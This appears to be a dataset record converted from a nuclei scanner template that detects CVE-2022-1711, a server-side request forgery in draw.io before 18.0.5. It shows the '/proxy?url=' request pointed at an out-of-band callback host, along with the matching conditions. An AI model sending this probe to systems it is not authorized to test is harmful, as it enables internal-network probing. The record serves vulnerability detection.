# Slot: e53740eca6bae2de
## Domain
security/nuclei/high

## Invariant
draw.io < 18.0.5 - Server Side Request Forgery (SSRF)

## Context
tags: cve, cve2022, ssrf, drawio, diagrams, jgraph, vuln
cwe: CWE-918
provenance: nuclei-templates/http/cves/2022/CVE-2022-1711.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/proxy?url=http://{{interactsh-url}}']

## Gate
- dsl part=body values=['status_code == 200', "contains(interactsh_protocol, 'dns')", "contains(content_type, 'application/octet-stream')"] cond=and

## Embedding
9/L77w39+gL8DQb1BBP4/+4ECQQTAwfg8A0A9vnTD/T6/wMCAfsBAAIB4vXw8vkHBgYH7f0PGQEqBAYFBQPeBggS/ewDAfP58QYLCfv4AfDr/wP9Bwv1GSQL8/IfBukSGfzuf/4B+RMJ9fvp//7++g3uC/kGCPgB/wgO/Qf69hwICfsS+f/4BfUDD/4GC/n2Agn1Ev3x9BftDfQK+w73Agfp+SH83AET/vvyCQXpBv73+gcI+//qB//39/oNF/MD7AgE//n+8/oh//sE8PQA+QAD5/sOFegDAQkR+eXu5pD4AgAF+Aj79gsZHuvX/f4JAPoC9/72+QQROAT66fsN/uEDAPAT+AL9+QPwCPUI/QMbBQ4FEwb7+Pj8/xj89uoUBgT7K/35Iwf7Dhr67QcMCQAD//Uh7/YMAf3w7PIP/qIDGBHz/xPt6AD+CQTqBhES8xv+B/43CP0BAgAS/eX7EwoNCfv7AfjyCfUTAv0KBhP+9v77/BELBPv9CwjyCQXu

## Metadata
- source: marked
- severity: high
